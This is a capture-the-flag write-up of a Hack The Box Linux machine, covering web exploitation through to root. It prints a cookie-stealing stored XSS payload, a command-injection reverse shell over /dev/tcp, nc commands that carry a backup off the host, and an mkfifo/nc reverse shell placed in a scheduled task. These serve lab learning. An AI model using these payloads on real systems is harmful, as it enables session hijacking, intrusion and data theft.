---
title: "HTB: Imagery"
subtitle: "Linux · Season 9"
date: 2026-12-10T09:00:00+01:00
description: "An image gallery with stored XSS, an admin session to steal, a command injection in a test feature, and a password-protected backup that held the app database."
tags: ["htb", "linux", "web", "xss", "command-injection", "privesc"]
aliases: ["/posts/htb-imagery/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | Hack The Box (Season 9) |
| **Difficulty** | Medium |
| **Operating system** | Linux |
| **Skills** | Stored XSS, session hijacking, command injection, encrypted backup, privesc |

## Overview

Imagery is an image management app running on Python (Werkzeug). The main path is stored XSS to steal an admin session, then a command injection in a test feature, then reading a backup of the application.

## Enumeration

The scan showed SSH and a web app on port 8000:

```text
8000/tcp open http-alt Werkzeug/3.1.3 Python/3.12.7
```

The app had a login and a small image gallery. I created an account and started checking the image upload and display features.

## Stored XSS and admin session

The gallery rendered uploaded metadata in the page. I put an XSS payload in a field that was later viewed by an admin, pointing the browser to my listener:

```html
<img src=x onerror="fetch('http://<tun0-ip>:8000/' + btoa(document.cookie))">
```

I started a listener on port 8000 and waited. The callback arrived with a base64-encoded cookie.

I decoded it and replaced my session cookie with the value from the admin. Reloading the page logged me in as the admin user.

With admin access I could use the app's test features.

## Command injection

One of the test features took a value and passed it to the server. The input reached a shell command. I used a callback payload:

```text
"; bash -c '/bin/bash -i >& /dev/tcp/<tun0-ip>/1338 0>&1' "
```

I had a listener on port 1338. The response connected back and I had a shell.

## The encrypted backup

The app directory had an encrypted backup archive:

```text
web_<date>.zip.aes
```

I transferred it back to my machine over a listener:

```bash
nc -q 0 <tun0-ip> 80 < web_<date>.zip.aes
```

On my side:

```bash
sudo nc -nlvp 80 > file
```

The archive used AES Crypt. I decrypted it with a Python helper and rockyou as the wordlist. The password cracked quickly.

Inside the archive was `db.json`, the application database. It had user records with password hashes and roles, including an admin account and a test user.

## Privilege escalation

Using the database and the application features, I reached the box's task scheduler (`auto`). I added a scheduled task that called back to my listener:

```bash
auto add --schedule "* * * * *" \
  --command "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <tun0-ip> 1338 >/tmp/f" \
  --name pwn
```

When the job ran it connected back as root. I read the root flag.

## Why this works

- Stored XSS in content that an admin views becomes session theft.
- A debug/test feature that runs user input in a shell is remote code execution.
- The backup archive was readable by the web user and its password was weak.
- The application ran scheduled jobs as a privileged user.

## What I take from it

- When you see an admin viewing user content, test stored XSS. The goal is the admin's session, not an alert box.
- After getting a shell, look for backups, config files and databases. They often hold the credentials for the next step.
- Test every "test" or "debug" feature you find. They are rarely meant for production.
- Check scheduled tasks and app-level schedulers for privilege escalation.

## What I'd do differently next time

I would write a clear list of every account and hash found in `db.json` and test them against SSH as well as the web app.


Machine: [HTB — Imagery](https://app.hackthebox.com/machines/Imagery)
